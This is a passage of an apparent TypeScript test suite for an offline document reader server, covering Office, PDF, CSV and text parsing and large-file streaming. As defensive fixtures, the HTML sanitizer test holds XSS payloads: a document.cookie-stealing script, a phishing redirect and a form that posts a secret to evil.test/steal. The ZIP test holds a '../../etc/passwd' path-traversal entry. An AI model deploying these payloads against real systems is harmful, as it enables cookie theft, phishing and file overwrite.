import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import zlib from 'node:zlib';
import express from 'express';
import { ProcuratorDatabase } from '../src/server/db';
import { createApiRouter } from '../src/server/routes';
import { RandomAccessZip } from '../src/server/zipReader';
import { classifyReaderKind } from '../src/shared/filePreview';

/* =========================================================================
 * MINIMAL STANDARDS-COMPLIANT ZIP BUILDER (FOR REAL DOCX/XLSX/PPTX/ODT/ODS/ODP)
 * ========================================================================= */

const CRC32_TABLE = (() => {
  const tbl = new Uint32Array(256);
  for (let i = 0; i < 256; i += 1) {
    let c = i;
    for (let k = 0; k < 8; k += 1) {
      c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
    }
    tbl[i] = c >>> 0;
  }
  return tbl;
})();

function crc32(buf: Buffer): number {
  let c = 0xffffffff;
  for (let i = 0; i < buf.length; i += 1) {
    c = CRC32_TABLE[(c ^ buf[i]) & 0xff] ^ (c >>> 8);
  }
  return (c ^ 0xffffffff) >>> 0;
}

function buildZipBuffer(entries: Array<{ name: string; data: Buffer | string; deflate?: boolean }>): Buffer {
  const localParts: Buffer[] = [];
  const cdParts: Buffer[] = [];
  let offset = 0;

  for (const item of entries) {
    const raw = typeof item.data === 'string' ? Buffer.from(item.data, 'utf8') : item.data;
    const useDeflate = item.deflate !== false;
    const comp = useDeflate ? zlib.deflateRawSync(raw) : raw;
    const method = useDeflate ? 8 : 0;
    const crc = crc32(raw);
    const nameBuf = Buffer.from(item.name, 'utf8');

    const local = Buffer.alloc(30 + nameBuf.length);
    local.writeUInt32LE(0x04034b50, 0);
    local.writeUInt16LE(20, 4);
    local.writeUInt16LE(0, 6);
    local.writeUInt16LE(method, 8);
    local.writeUInt16LE(0, 10);
    local.writeUInt16LE(0, 12);
    local.writeUInt32LE(crc, 14);
    local.writeUInt32LE(comp.length, 18);
    local.writeUInt32LE(raw.length, 22);
    local.writeUInt16LE(nameBuf.length, 26);
    local.writeUInt16LE(0, 28);
    nameBuf.copy(local, 30);

    localParts.push(local, comp);

    const cd = Buffer.alloc(46 + nameBuf.length);
    cd.writeUInt32LE(0x02014b50, 0);
    cd.writeUInt16LE(20, 4);
    cd.writeUInt16LE(20, 6);
    cd.writeUInt16LE(0, 8);
    cd.writeUInt16LE(method, 10);
    cd.writeUInt16LE(0, 12);
    cd.writeUInt16LE(0, 14);
    cd.writeUInt32LE(crc, 16);
    cd.writeUInt32LE(comp.length, 20);
    cd.writeUInt32LE(raw.length, 24);
    cd.writeUInt16LE(nameBuf.length, 28);
    cd.writeUInt16LE(0, 30);
    cd.writeUInt16LE(0, 32);
    cd.writeUInt16LE(0, 34);
    cd.writeUInt16LE(0, 36);
    cd.writeUInt32LE(0, 38);
    cd.writeUInt32LE(offset, 42);
    nameBuf.copy(cd, 46);
    cdParts.push(cd);

    offset += local.length + comp.length;
  }

  const cdBuf = Buffer.concat(cdParts);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(0, 4);
  eocd.writeUInt16LE(0, 6);
  eocd.writeUInt16LE(entries.length, 8);
  eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(cdBuf.length, 12);
  eocd.writeUInt32LE(offset, 16);
  eocd.writeUInt16LE(0, 20);

  return Buffer.concat([...localParts, cdBuf, eocd]);
}

// Valid 1x1 PNG pixel
const TINY_PNG = Buffer.from(
  '89504e470d0a1a0a0000000d4948445200000001000000010802000000907753de0000000c49444154789c63f8cfc000000301010018dd8db00000000049454e44ae426082',
  'hex'
);

// Build a valid N-page PDF document
function buildMultiPagePdf(pageCount: number): Buffer {
  const objects: string[] = [];
  const kidsRefs: string[] = [];
  const firstPageObj = 3;
  const contentObjStart = firstPageObj + pageCount;
  const fontObjNum = contentObjStart + pageCount;

  for (let i = 0; i < pageCount; i += 1) {
    kidsRefs.push(`${firstPageObj + i} 0 R`);
  }

  objects.push(`1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n`);
  objects.push(`2 0 obj\n<< /Type /Pages /Kids [${kidsRefs.join(' ')}] /Count ${pageCount} >>\nendobj\n`);

  for (let i = 0; i < pageCount; i += 1) {
    const pageNum = firstPageObj + i;
    const contentNum = contentObjStart + i;
    objects.push(
      `${pageNum} 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 ${fontObjNum} 0 R >> >> /Contents ${contentNum} 0 R >>\nendobj\n`
    );
  }
  for (let i = 0; i < pageCount; i += 1) {
    const contentNum = contentObjStart + i;
    const stream = `BT /F1 14 Tf 72 720 Td (Textbook Page ${i + 1} of ${pageCount}) Tj ET`;
    objects.push(
      `${contentNum} 0 obj\n<< /Length ${stream.length} >>\nstream\n${stream}\nendstream\nendobj\n`
    );
  }
  objects.push(`${fontObjNum} 0 obj\n<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>\nendobj\n`);

  const chunks: Buffer[] = [Buffer.from('%PDF-1.4\n', 'ascii')];
  const offsets: number[] = [0];
  let bytePos = chunks[0].length;
  for (const obj of objects) {
    offsets.push(bytePos);
    const b = Buffer.from(obj, 'ascii');
    chunks.push(b);
    bytePos += b.length;
  }

  const xrefOffset = bytePos;
  let xref = `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n`;
  for (let i = 1; i < offsets.length; i += 1) {
    xref += `${String(offsets[i]).padStart(10, '0')} 00000 n \n`;
  }
  xref += `trailer\n<< /Size ${objects.length + 1} /Root 1 0 R >>\nstartxref\n${xrefOffset}\n%%EOF\n`;
  chunks.push(Buffer.from(xref, 'ascii'));
  return Buffer.concat(chunks);
}

/* =========================================================================
 * TEST RUNNER
 * ========================================================================= */

let passed = 0;
let failed = 0;

async function test(name: string, fn: () => Promise<void> | void) {
  try {
    await fn();
    passed += 1;
    console.log(`  PASS  ${name}`);
  } catch (err) {
    failed += 1;
    console.error(`  FAIL  ${name}`);
    console.error(err);
  }
}

async function main() {
  const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'procurator-reader-test-'));
  let store = new ProcuratorDatabase(tmpRoot);
  const app = express();
  app.use(express.json({ limit: '50mb' }));
  app.use(express.urlencoded({ extended: true, limit: '50mb' }));
  app.use('/api', createApiRouter(store));

  const server = http.createServer(app);
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', () => resolve()));
  const addr = server.address() as { port: number };
  const baseUrl = `http://127.0.0.1:${addr.port}`;

  let appToken: string | null = null;

  const apiJson = async <T = any>(
    urlPath: string,
    opts?: { method?: string; body?: unknown; headers?: Record<string, string> }
  ): Promise<{ status: number; data: T }> => {
    const headers: Record<string, string> = { ...(opts?.headers || {}) };
    if (appToken) headers['X-Procurator-App-Token'] = appToken;
    if (opts?.body !== undefined && !headers['Content-Type']) {
      headers['Content-Type'] = 'application/json';
    }
    const res = await fetch(`${baseUrl}${urlPath}`, {
      method: opts?.method || 'GET',
      headers,
      body: opts?.body !== undefined ? JSON.stringify(opts.body) : undefined,
    });
    const text = await res.text();
    let data: any = text;
    try {
      data = JSON.parse(text);
    } catch {
      // keep raw
    }
    return { status: res.status, data };
  };

  const uploadBufferViaChunked = async (
    displayName: string,
    buf: Buffer,
    mimeType = 'application/octet-stream',
    opts?: { ownerType?: string; ownerId?: string; category?: string; folderId?: string | null; chunkSize?: number }
  ) => {
    const init = await apiJson<{ sessionId: string; chunkSize: number }>('/api/files/upload/init', {
      method: 'POST',
      body: {
        ownerType: opts?.ownerType || 'resource',
        ownerId: opts?.ownerId || 'reader-suite',
        category: opts?.category || 'Documents',
        folderId: opts?.folderId ?? null,
        displayName,
        mimeType,
        totalBytes: buf.length,
        chunkSize: opts?.chunkSize || 4 * 1024 * 1024,
      },
    });
    assert.equal(init.status, 201, `upload/init failed for ${displayName}: ${JSON.stringify(init.data)}`);

    const sessionId = init.data.sessionId;
    const chunkSize = init.data.chunkSize;
    let offset = 0;
    while (offset < buf.length) {
      const slice = buf.subarray(offset, Math.min(buf.length, offset + chunkSize));
      const headers: Record<string, string> = {
        'Content-Type': 'application/octet-stream',
        'X-Chunk-Offset': String(offset),
      };
      if (appToken) headers['X-Procurator-App-Token'] = appToken;
      const chunkRes = await fetch(`${baseUrl}/api/files/upload/${sessionId}/chunk?offset=${offset}`, {
        method: 'PUT',
        headers,
        body: new Uint8Array(slice),
      });
      assert.equal(chunkRes.status, 200);
      const chunkJson = (await chunkRes.json()) as { receivedBytes: number };
      offset = chunkJson.receivedBytes;
    }

    const done = await apiJson<any>(`/api/files/upload/${sessionId}/complete`, {
      method: 'POST',
      body: { conflictPolicy: 'keep_both' },
    });
    assert.equal(done.status, 201);
    return done.data;
  };

  console.log('\n=== Universal Offline File Reader & Large-File Streaming Test Suite ===');

  try {
    await test('Universal reader classifier maps all supported formats accurately', () => {
      assert.equal(classifyReaderKind('book.pdf', 'application/pdf'), 'pdf');
      assert.equal(classifyReaderKind('notes.docx', ''), 'word');
      assert.equal(classifyReaderKind('legacy.doc', ''), 'word');
      assert.equal(classifyReaderKind('memo.rtf', ''), 'word');
      assert.equal(classifyReaderKind('thesis.odt', ''), 'word');
      assert.equal(classifyReaderKind('sheet.xlsx', ''), 'spreadsheet');
      assert.equal(classifyReaderKind('macro.xlsm', ''), 'spreadsheet');
      assert.equal(classifyReaderKind('old.xls', ''), 'spreadsheet');
      assert.equal(classifyReaderKind('calc.ods', ''), 'spreadsheet');
      assert.equal(classifyReaderKind('dataset.csv', 'text/csv'), 'spreadsheet');
      assert.equal(classifyReaderKind('table.tsv', ''), 'spreadsheet');
      assert.equal(classifyReaderKind('deck.pptx', ''), 'presentation');
      assert.equal(classifyReaderKind('old.ppt', ''), 'presentation');
      assert.equal(classifyReaderKind('slides.odp', ''), 'presentation');
      assert.equal(classifyReaderKind('page.html', 'text/html'), 'html');
      assert.equal(classifyReaderKind('doc.xhtml', ''), 'html');
      assert.equal(classifyReaderKind('readme.md', ''), 'markdown');
      assert.equal(classifyReaderKind('data.json', ''), 'json');
      assert.equal(classifyReaderKind('main.py', ''), 'code');
      assert.equal(classifyReaderKind('paper.tex', ''), 'code');
      assert.equal(classifyReaderKind('styles.css', ''), 'code');
      assert.equal(classifyReaderKind('plain.txt', ''), 'text');
      assert.equal(classifyReaderKind('photo.webp', ''), 'image');
      assert.equal(classifyReaderKind('vector.svg', ''), 'image');
      assert.equal(classifyReaderKind('lecture.mp4', ''), 'video');
      assert.equal(classifyReaderKind('voice.flac', ''), 'audio');
      assert.equal(classifyReaderKind('archive.zip', ''), 'zip');
      assert.equal(classifyReaderKind('binary.exe', ''), 'unsupported');
    });

    await test('Word reader parses DOCX (headings, tables, lists, OMML math, headers/footers, page breaks, embedded PNG)', async () => {
      const docxBuf = buildZipBuffer([
        {
          name: 'word/document.xml',
          data: `<?xml version="1.0" encoding="UTF-8"?>
          <w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"
                      xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"
                      xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main"
                      xmlns:m="http://schemas.openxmlformats.org/officeDocument/2006/math">
            <w:body>
              <w:p><w:pPr><w:pStyle w:val="Heading1"/></w:pPr><w:r><w:t>Chapter 1: Thermodynamics</w:t></w:r></w:p>
              <w:p><w:r><w:rPr><w:b/></w:rPr><w:t>Important:</w:t></w:r><w:r><w:t> Energy is conserved.</w:t></w:r></w:p>
              <w:p><m:oMath><m:f><m:num><m:t>dQ</m:t></m:num><m:den><m:t>T</m:t></m:den></m:f></m:oMath></w:p>
              <w:p><w:pPr><w:numPr><w:ilvl w:val="0"/></w:numPr></w:pPr><w:r><w:t>First law bullet</w:t></w:r></w:p>
              <w:tbl><w:tr><w:tc><w:p><w:r><w:t>Symbol</w:t></w:r></w:p></w:tc><w:tc><w:p><w:r><w:t>Meaning</w:t></w:r></w:p></w:tc></w:tr>
                     <w:tr><w:tc><w:p><w:r><w:t>S</w:t></w:r></w:p></w:tc><w:tc><w:p><w:r><w:t>Entropy</w:t></w:r></w:p></w:tc></w:tr></w:tbl>
              <w:p><w:r><w:drawing><a:blip r:embed="rIdImg1"/></w:drawing></w:r></w:p>
              <w:p><w:r><w:br w:type="page"/></w:r></w:p>
            </w:body>
          </w:document>`,
        },
        {
          name: 'word/_rels/document.xml.rels',
          data: `<Relationships><Relationship Id="rIdImg1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="media/img1.png"/></Relationships>`,
        },
        { name: 'word/header1.xml', data: `<w:hdr xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:p><w:r><w:t>GATE Physics Notes</w:t></w:r></w:p></w:hdr>` },
        { name: 'word/footer1.xml', data: `<w:ftr xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:p><w:r><w:t>Confidential Study Guide</w:t></w:r></w:p></w:ftr>` },
        { name: 'word/media/img1.png', data: TINY_PNG, deflate: false },
      ]);

      const uploaded = await uploadBufferViaChunked('thermo.docx', docxBuf);
      const res = await apiJson<any>(`/api/files/${uploaded.id}/reader/word`);
      assert.equal(res.status, 200);
      assert.equal(res.data.fidelity, 'high');
      assert.equal(res.data.headings.length, 1);
      assert.equal(res.data.headings[0].text, 'Chapter 1: Thermodynamics');
      assert.ok(res.data.headers.includes('GATE Physics Notes'));
      assert.ok(res.data.footers.includes('Confidential Study Guide'));
      assert.equal(res.data.pageBreakCount, 1);
      assert.ok(res.data.html.includes('katex'), 'OMML equation should render with KaTeX');
      assert.ok(res.data.html.includes('Entropy'));
      assert.ok(res.data.html.includes('data-reader-asset="word/media/img1.png"'));

      // Verify embedded image loads cleanly via authenticated endpoint
      const imgRes = await fetch(`${baseUrl}/api/files/${uploaded.id}/reader/asset/word/media/img1.png`);
      assert.equal(imgRes.status, 200);
      assert.equal(imgRes.headers.get('content-type'), 'image/png');
      const imgBuf = Buffer.from(await imgRes.arrayBuffer());
      assert.ok(imgBuf.equals(TINY_PNG));
    });

    await test('Word reader parses ODT, RTF, and legacy OLE2 DOC (clearly labeled simplified)', async () => {
      // ODT
      const odtBuf = buildZipBuffer([
        {
          name: 'content.xml',
          data: `<office:document-content><office:body><office:text><text:h text:outline-level="1">ODT Heading</text:h><text:p>Offline OpenDocument text.</text:p></office:text></office:body></office:document-content>`,
        },
      ]);
      const odtFile = await uploadBufferViaChunked('essay.odt', odtBuf);
      const odtRes = await apiJson<any>(`/api/files/${odtFile.id}/reader/word`);
      assert.equal(odtRes.status, 200);
      assert.equal(odtRes.data.fidelity, 'high');
      assert.ok(odtRes.data.html.includes('Offline OpenDocument text.'));

      // RTF
      const rtfBuf = Buffer.from('{\\rtf1\\ansi{\\fonttbl{\\f0 Arial;}}Hello \\b Bold\\b0  Caf\\u233?\\par Second line.}', 'latin1');
      const rtfFile = await uploadBufferViaChunked('memo.rtf', rtfBuf);
      const rtfRes = await apiJson<any>(`/api/files/${rtfFile.id}/reader/word`);
      assert.equal(rtfRes.status, 200);
      assert.ok(rtfRes.data.html.includes('<strong>'));
      assert.ok(rtfRes.data.html.includes('Café'));

      // Legacy OLE2 .doc
      const oleHeader = Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]);
      const docText = Buffer.from('Legacy Word 97-2003 Syllabus Document\r\nSection One Content', 'utf16le');
      const docBuf = Buffer.concat([oleHeader, Buffer.alloc(64), docText, Buffer.alloc(16)]);
      const docFile = await uploadBufferViaChunked('legacy.doc', docBuf);
      const docRes = await apiJson<any>(`/api/files/${docFile.id}/reader/word`);
      assert.equal(docRes.status, 200);
      assert.equal(docRes.data.fidelity, 'simplified');
      assert.ok(docRes.data.html.includes('Legacy Word 97-2003 Syllabus Document'));
    });

    await test('Spreadsheet reader handles 100,000-row XLSX with formulas + ignores VBA macros safely', async () => {
      const t0 = Date.now();
      const bigRows: string[] = ['<row r="1"><c r="A1" t="inlineStr"><is><t>ID</t></is></c><c r="B1" t="inlineStr"><is><t>Value</t></is></c></row>'];
      for (let r = 2; r <= 100_000; r += 1) {
        bigRows.push(`<row r="${r}"><c r="A${r}"><v>${r}</v></c><c r="B${r}"><v>${r * 10}</v></c></row>`);
      }

      const xlsxBuf = buildZipBuffer([
        {
          name: 'xl/workbook.xml',
          data: `<workbook xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets><sheet name="Summary" sheetId="1" r:id="rId1"/><sheet name="BigData" sheetId="2" r:id="rId2"/></sheets></workbook>`,
        },
        {
          name: 'xl/_rels/workbook.xml.rels',
          data: `<Relationships><Relationship Id="rId1" Target="worksheets/sheet1.xml"/><Relationship Id="rId2" Target="worksheets/sheet2.xml"/></Relationships>`,
        },
        {
          name: 'xl/sharedStrings.xml',
          data: `<sst><si><t>Total Score</t></si></sst>`,
        },
        {
          name: 'xl/worksheets/sheet1.xml',
          data: `<worksheet><sheetViews><sheetView><pane ySplit="1"/></sheetView></sheetViews><sheetData><row r="1"><c r="A1" t="s"><v>0</v></c><c r="B1"><f>SUM(C1:C5)</f><v>420</v></c></row></sheetData></worksheet>`,
        },
        {
          name: 'xl/worksheets/sheet2.xml',
          data: `<worksheet><sheetData>${bigRows.join('')}</sheetData></worksheet>`,
        },
        // Include macro payload to prove macros are ignored, never executed
        { name: 'xl/vbaProject.bin', data: Buffer.from('FAKE_VBA_MACRO_PAYLOAD'), deflate: false },
      ]);

      const uploaded = await uploadBufferViaChunked('budget_100k.xlsm', xlsxBuf);
      const meta = await apiJson<any>(`/api/files/${uploaded.id}/reader/spreadsheet/meta`);
      assert.equal(meta.status, 200);
      assert.equal(meta.data.hasMacrosIgnored, true);
      assert.equal(meta.data.sheets.length, 2);
      assert.equal(meta.data.sheets[1].rowCount, 100_000);

      // Verify formula + stored calculated value on Summary sheet
      const sumRows = await apiJson<any>(`/api/files/${uploaded.id}/reader/spreadsheet/rows?sheet=Summary&startRow=0&rowCount=10`);
      assert.equal(sumRows.status, 200);
      assert.equal(sumRows.data.rows[0].cells[0].v, 'Total Score');
      assert.equal(sumRows.data.rows[0].cells[1].v, '420');
      assert.equal(sumRows.data.rows[0].cells[1].f, '=SUM(C1:C5)');

      // Verify paginated window at row 99,990–100,000
      const tailRows = await apiJson<any>(`/api/files/${uploaded.id}/reader/spreadsheet/rows?sheet=BigData&startRow=99990&rowCount=10`);
      assert.equal(tailRows.status, 200);
      assert.equal(tailRows.data.rows.length, 10);
      assert.equal(tailRows.data.rows[9].rowIndex, 99_999);
      assert.equal(tailRows.data.rows[9].cells[0].v, '100000');
      assert.equal(tailRows.data.rows[9].cells[1].v, '1000000');

      // Search formula/value
      const searchRes = await apiJson<any>(`/api/files/${uploaded.id}/reader/spreadsheet/search?q=SUM`);
      assert.equal(searchRes.status, 200);
      assert.ok(searchRes.data.matches.some((m: any) => m.cellRef === 'B1'));

      console.log(`    [Perf] 100,000-row XLSX upload+parse+window+search completed in ${Date.now() - t0} ms`);
    });

    await test('Spreadsheet reader streams 100,000-row CSV using disk-offset checkpoints', async () => {
      const lines: string[] = ['RowId,Category,Amount'];
      for (let i = 1; i < 100_000; i += 1) {
        lines.push(`${i},Cat_${i % 10},${(i * 1.5).toFixed(2)}`);
      }
      const csvBuf = Buffer.from(lines.join('\n') + '\n', 'utf8');
      const uploaded = await uploadBufferViaChunked('records_100k.csv', csvBuf, 'text/csv');

      const meta = await apiJson<any>(`/api/files/${uploaded.id}/reader/spreadsheet/meta`);
      assert.equal(meta.status, 200);
      assert.equal(meta.data.sheets[0].rowCount, 100_000);

      const page = await apiJson<any>(`/api/files/${uploaded.id}/reader/spreadsheet/rows?startRow=99995&rowCount=5`);
      assert.equal(page.status, 200);
      assert.equal(page.data.rows.length, 5);
      assert.equal(page.data.rows[4].cells[0].v, '99999');
    });

    await test('Presentation reader lazily loads a 250-slide PPTX with speaker notes and embedded images', async () => {
      const entries: Array<{ name: string; data: Buffer | string; deflate?: boolean }> = [];
      const sldIds: string[] = [];
      const presRels: string[] = [];

      for (let i = 1; i <= 250; i += 1) {
        sldIds.push(`<p:sldId id="${255 + i}" r:id="rId${i}"/>`);
        presRels.push(`<Relationship Id="rId${i}" Target="slides/slide${i}.xml"/>`);
        const extraImg = i === 250 ? `<p:pic><p:nvPicPr><p:cNvPr id="2" name="pic" descr="Final Diagram"/></p:nvPicPr><p:blipFill><a:blip r:embed="rIdPic"/></p:blipFill></p:pic>` : '';
        entries.push({
          name: `ppt/slides/slide${i}.xml`,
          data: `<p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><p:cSld><p:spTree><p:sp><p:nvSpPr><p:nvPr><p:ph type="title"/></p:nvPr></p:nvSpPr><p:txBody><a:p><a:t>Lecture Slide ${i}</a:t></a:p></p:txBody></p:sp><p:sp><p:txBody><a:p><a:t>Key concept number ${i}</a:t></a:p></p:txBody></p:sp>${extraImg}</p:spTree></p:cSld></p:sld>`,
        });
      }
      entries.push({
        name: 'ppt/slides/_rels/slide250.xml.rels',
        data: `<Relationships><Relationship Id="rIdPic" Target="../media/slide250.png"/><Relationship Id="rIdNotes" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/notesSlide" Target="../notesSlides/notesSlide250.xml"/></Relationships>`,
      });
      entries.push({
        name: 'ppt/notesSlides/notesSlide250.xml',
        data: `<p:notes xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main"><p:cSld><p:spTree><p:sp><p:txBody><a:p><a:t>Remember to summarize chapter 12.</a:t></a:p></p:txBody></p:sp></p:spTree></p:cSld></p:notes>`,
      });
      entries.push({ name: 'ppt/media/slide250.png', data: TINY_PNG, deflate: false });
      entries.push({
        name: 'ppt/presentation.xml',
        data: `<p:presentation xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><p:sldIdLst>${sldIds.join('')}</p:sldIdLst><p:sldSz cx="12192000" cy="6858000"/></p:presentation>`,
      });
      entries.push({
        name: 'ppt/_rels/presentation.xml.rels',
        data: `<Relationships>${presRels.join('')}</Relationships>`,
      });

      const pptxBuf = buildZipBuffer(entries);
      const uploaded = await uploadBufferViaChunked('course_250_slides.pptx', pptxBuf);

      const meta = await apiJson<any>(`/api/files/${uploaded.id}/reader/slides/meta`);
      assert.equal(meta.status, 200);
      assert.equal(meta.data.slideCount, 250);

      const lastSlide = await apiJson<any>(`/api/files/${uploaded.id}/reader/slides/249`);
      assert.equal(lastSlide.status, 200);
      assert.equal(lastSlide.data.title, 'Lecture Slide 250');
      assert.ok(lastSlide.data.notes.includes('summarize chapter 12'));
      assert.ok(lastSlide.data.elements.some((e: any) => e.type === 'image' && e.assetKey === 'ppt/media/slide250.png'));

      const slideImg = await fetch(`${baseUrl}/api/files/${uploaded.id}/reader/asset/ppt/media/slide250.png`);
      assert.equal(slideImg.status, 200);
      assert.ok(Buffer.from(await slideImg.arrayBuffer()).equals(TINY_PNG));
    });

    await test('1,000-page PDF streams via authenticated HTTP Range (206 Partial Content)', async () => {
      const pdfBuf = buildMultiPagePdf(1000);
      const uploaded = await uploadBufferViaChunked('textbook_1000_pages.pdf', pdfBuf, 'application/pdf');

      const rangeRes = await fetch(`${baseUrl}/api/files/${uploaded.id}/content`, {
        headers: { Range: 'bytes=0-65535' },
      });
      assert.equal(rangeRes.status, 206);
      assert.ok((rangeRes.headers.get('content-range') || '').includes(`/${pdfBuf.length}`));
      const headChunk = Buffer.from(await rangeRes.arrayBuffer());
      assert.equal(headChunk.subarray(0, 8).toString('ascii'), '%PDF-1.4');

      // Tail range for PDF xref table
      const tailStart = Math.max(0, pdfBuf.length - 4096);
      const tailRes = await fetch(`${baseUrl}/api/files/${uploaded.id}/content`, {
        headers: { Range: `bytes=${tailStart}-${pdfBuf.length - 1}` },
      });
      assert.equal(tailRes.status, 206);
      const tailText = Buffer.from(await tailRes.arrayBuffer()).toString('ascii');
      assert.ok(tailText.includes('%%EOF'));
    });

    await test('Chunked text reader preserves multi-byte UTF-8 characters across chunk boundaries & streams search', async () => {
      // Craft exact UTF-8 content where 4-byte emoji 🚀 and 3-byte CJK 日本語 straddle byte 4096
      const prefix = 'A'.repeat(4094);
      const original = `${prefix}🚀日本語πé\nLine Two: TARGET_NEEDLE_XYZ\n${'B'.repeat(6000)}\nFinal Line`;
      const uploaded = await uploadBufferViaChunked('unicode_boundary.txt', Buffer.from(original, 'utf8'), 'text/plain');

      let reconstructed = '';
      let offset: number | null = 0;
      let loops = 0;
      while (offset !== null && loops < 20) {
        const chunkRes: { status: number; data: { text: string; nextOffset: number | null } } = await apiJson(
          `/api/files/${uploaded.id}/text-chunk?offset=${offset}&length=4096`
        );
        assert.equal(chunkRes.status, 200);
        reconstructed += chunkRes.data.text;
        offset = chunkRes.data.nextOffset;
        loops += 1;
      }
      assert.equal(reconstructed, original, 'Reassembled chunks must match original UTF-8 byte-for-byte with zero lost chars');
      assert.ok(!reconstructed.includes('\uFFFD'), 'Zero replacement characters allowed across UTF-8 chunk seams');

      const search = await apiJson<any>(`/api/files/${uploaded.id}/text-search?q=TARGET_NEEDLE_XYZ`);
      assert.equal(search.status, 200);
      assert.equal(search.data.totalMatches, 1);
      assert.equal(search.data.matches[0].lineNumber, 2);
    });

    await test('Sandboxed HTML reader strips scripts/handlers/forms/external URLs, injects CSP, and inlines local sibling assets', async () => {
      // Upload sibling CSS + PNG in same owner/category/folder
      await uploadBufferViaChunked('style.css', Buffer.from('body { color: #222; background: url("https://evil.test/bg.png"); }'), 'text/css', {
        ownerType: 'resource',
        ownerId: 'html-box',
        category: 'Web',
      });
      await uploadBufferViaChunked('diagram.png', TINY_PNG, 'image/png', {
        ownerType: 'resource',
        ownerId: 'html-box',
        category: 'Web',
      });

      const maliciousHtml = `<!DOCTYPE html>
      <html>
        <head>
          <title>Offline Lecture Page</title>
          <meta http-equiv="refresh" content="0;url=https://evil.test/phish" />
          <link rel="stylesheet" href="style.css" />
          <link rel="stylesheet" href="https://cdn.evil.test/hack.css" />
          <script>window.stolen = document.cookie;</script>
        </head>
        <body onload="alert('xss')">
          <h1>Safe Heading</h1>
          <img src="diagram.png" onerror="alert(1)" />
          <a href="javascript:alert(2)">Bad Link</a>
          <a href="https://tracker.evil.test/ping">External Link</a>
          <form action="https://evil.test/steal"><input name="secret" /></form>
          <iframe src="https://evil.test/embed"></iframe>
        </body>
      </html>`;

      const htmlFile = await uploadBufferViaChunked('lecture.html', Buffer.from(maliciousHtml, 'utf8'), 'text/html', {
        ownerType: 'resource',
        ownerId: 'html-box',
        category: 'Web',
      });

      const res = await apiJson<any>(`/api/files/${htmlFile.id}/reader/html`);
      assert.equal(res.status, 200);
      const doc: string = res.data.sanitizedSrcDoc;
      assert.ok(doc.includes("script-src 'none'"), 'Must inject lockdown CSP');
      assert.ok(doc.includes("connect-src 'none'"), 'Must disable network requests via CSP');
      assert.ok(!/<script/i.test(doc), 'Must strip all <script> tags');
      assert.ok(!/\bonload\s*=/i.test(doc), 'Must strip onload handler');
      assert.ok(!/\bonerror\s*=/i.test(doc), 'Must strip onerror handler');
      assert.ok(!/javascript:/i.test(doc), 'Must strip javascript: URLs');
      assert.ok(!/http-equiv\s*=\s*["']?refresh/i.test(doc), 'Must strip meta refresh redirects');
      assert.ok(!/<iframe/i.test(doc), 'Must strip nested iframes');
      assert.ok(!/<form\b/i.test(doc), 'Must neutralize forms');
      assert.ok(doc.includes('data:image/png;base64,'), 'Must safely inline local sibling PNG');
      assert.ok(doc.includes('data-inlined-asset="style.css"'), 'Must safely inline local sibling CSS');
      assert.ok(res.data.blockedScriptsCount >= 4);
      assert.ok(res.data.blockedExternalUrlsCount >= 3);
      assert.equal(res.data.inlinedLocalAssetsCount, 2);
    });

    await test('ZIP path traversal and corrupted Office files are rejected cleanly without crashing', async () => {
      const evilZip = buildZipBuffer([
        { name: '../../etc/passwd', data: 'root:x:0:0' },
        { name: 'safe.txt', data: 'hello' },
      ]);
      const zipPath = path.join(tmpRoot, 'evil.zip');
      fs.writeFileSync(zipPath, evilZip);
      const parsed = RandomAccessZip.open(zipPath);
      assert.equal(parsed.entries.length, 1);
      assert.equal(parsed.entries[0].name, 'safe.txt');

      // Corrupted DOCX returns clean 422 JSON
      const corrupt = await uploadBufferViaChunked('broken.docx', Buffer.from('NOT_A_REAL_DOCX_FILE_CONTENT'));
      const res = await apiJson<any>(`/api/files/${corrupt.id}/reader/word`);
      assert.equal(res.status, 422);
      assert.equal(res.data.error, 'INVALID_DOCUMENT');
    });

    await test('Reading progress, bookmarks, and Recently Opened Documents survive rename, move, and restart', async () => {
      const sampleFile = await uploadBufferViaChunked('calculus_v1.pdf', buildMultiPagePdf(20), 'application/pdf');
      const saveRes = await apiJson<any>(`/api/files/${sampleFile.id}/reading-progress`, {
        method: 'PUT',
        body: { lastPage: 14, totalPages: 20, zoom: 1.35, readingTheme: 'sepia', layoutMode: 'single' },
      });
      assert.equal(saveRes.status, 200);
      assert.equal(saveRes.data.lastPage, 14);

      const bmRes = await apiJson<any>(`/api/files/${sampleFile.id}/bookmarks`, {
        method: 'POST',
        body: { label: 'Integration by Parts', pageNumber: 14 },
      });
      assert.equal(bmRes.status, 201);

      // Rename the file
      const renameRes = await apiJson<any>(`/api/files/${sampleFile.id}`, {
        method: 'PUT',
        body: { displayName: 'calculus_final_edition.pdf' },
      });
      assert.equal(renameRes.status, 200);

      // Verify progress & recent docs reflect the renamed file under the same stable file_id
